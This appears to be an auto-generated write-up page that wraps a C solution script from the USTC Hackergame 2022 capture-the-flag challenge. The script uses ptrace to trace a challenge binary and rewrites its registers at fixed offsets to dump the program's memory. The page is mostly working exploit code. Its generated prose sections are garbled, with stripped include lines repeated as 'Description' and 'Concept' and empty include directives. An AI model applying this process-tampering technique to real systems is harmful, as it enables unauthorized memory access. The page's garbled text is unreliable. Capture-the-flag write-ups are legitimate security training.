# exp 1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45E219722D3B73AA`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: official/传达不到的文件/src/payload/exp_1.c
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/official/传达不到的文件/src/payload/exp_1.c
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

include  include  include include include include include include include include include  include  include  include  define long_size sizeof(long)

## Concept

include  include  include include include include include include include include include  include  include  include  define long_size sizeof(long)

## Objective

Use the documented exp 1 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exp 1
- miscellaneous

## Phases

### analysis: Review the documented script

include  include  include include include include include include include include include  include  include  include  define long_size sizeof(long)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exp 1

Run the documented exp 1 script with challenge-specific values.

```c
#include 
#include 

#include
#include
#include
#include
#include
#include
#include
#include

#include 
#include 

#include 
#include 

#define long_size sizeof(long)

void print_regs(struct user_regs_struct regs)
{
    printf("+++++++ return from syscall ++++++++\n");
    printf("RAX:    %#lx\n", regs.rax);
    printf("RBX:    %#lx\n", regs.rbx);
    printf("RCX:    %#lx\n", regs.rcx);
    printf("RDX:    %#lx\n", regs.rdx);
    printf("RSI:    %#lx\n", regs.rsi);
    printf("RDI:    %#lx\n", regs.rdi);
    printf("RBP:    %#lx\n", regs.rbp);
    printf("RSP:    %#lx\n", regs.rsp);
    printf("RIP:    %#lx\n", regs.rip);
    printf("R8:     %#lx\n", regs.r8);
    printf("R9:     %#lx\n", regs.r9);
    printf("R10:    %#lx\n", regs.r10);
    printf("R11:    %#lx\n", regs.r11);
    printf("R12:    %#lx\n", regs.r12);
    printf("R13:    %#lx\n", regs.r13);
    printf("R14:    %#lx\n", regs.r14);
    printf("R15:    %#lx\n", regs.r15);
    printf("EFLAGS: %#lx\n", regs.eflags);
    printf("CS:     %#lx\n", regs.cs);
    printf("SS:     %#lx\n", regs.ss);
    printf("DS:     %#lx\n", regs.ds);
    printf("ES:     %#lx\n", regs.es);
    printf("FS:     %#lx\n", regs.fs);
    printf("GS:     %#lx\n", regs.gs);
    printf("----------- end of regs ----------\n");
}

int main(){
   pid_t child;
   long orig_rax;
   child=fork();
   if(child==0){
      ptrace(PTRACE_TRACEME,0,NULL,NULL);
    //   execl("/home/v1me/workspace/hackergame2022-challenges/no_open/files/bin/chall",NULL,NULL);
      execl("/chall",NULL,NULL);
   }else{
        struct user_regs_struct regs, regs1;
        int i = 0;
        void *text_base = 0;

        wait(NULL);
        orig_rax = ptrace(PTRACE_PEEKUSER,child,8*ORIG_RAX,NULL);
        printf("orig_rax: %#llx\n",orig_rax);
        ptrace(PTRACE_GETREGS,child,NULL,&regs);
        printf("rip %#llx\n", regs.rip);
    

        while (1) {
            // ptrace(PTRACE_SYSCALL,child,NULL,NULL);
            ptrace(PTRACE_SYSCALL,child,NULL,NULL);
            wait(NULL);
            orig_rax = ptrace(PTRACE_PEEKUSER, child, 8 * ORIG_RAX, NULL);
            ptrace(PTRACE_GETREGS, child, NULL, &regs);
            // if (regs.rip =text_base && regs.rip<text_base+0x10000) {
                // print_regs(regs);
            // }
            if (regs.rip == text_base+0x1EF9) {
                print_regs(regs);
                memcpy(&regs1, &regs, sizeof(regs));
            }

            if (regs.rip == text_base+0x1F1B) {
                print_regs(regs);
                regs.rax = regs1.rax;
                regs.rdi = regs1.rdi;
                regs.rsi = text_base;
                regs.rdx = 0x6000;
                ptrace(PTRACE_SETREGS, child, NULL, &regs);
                break;
            }
            // if (orig_rax == SYS_read && regs.rdi == 3 && regs.rsi  / 0x100000000000 == 5) {
            //     printf("flag addr: %#llx\n", text_base+0x2020);
            //     uint64_t val =  ptrace(PTRACE_PEEKDATA, child, text_base+0x2020, NULL);
            //     printf("%#llx\n", &val);
            //     break;
            // } 
        }
   }
}
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `official/传达不到的文件/src/payload/exp_1.c`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/official/传达不到的文件/src/payload/exp_1.c

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
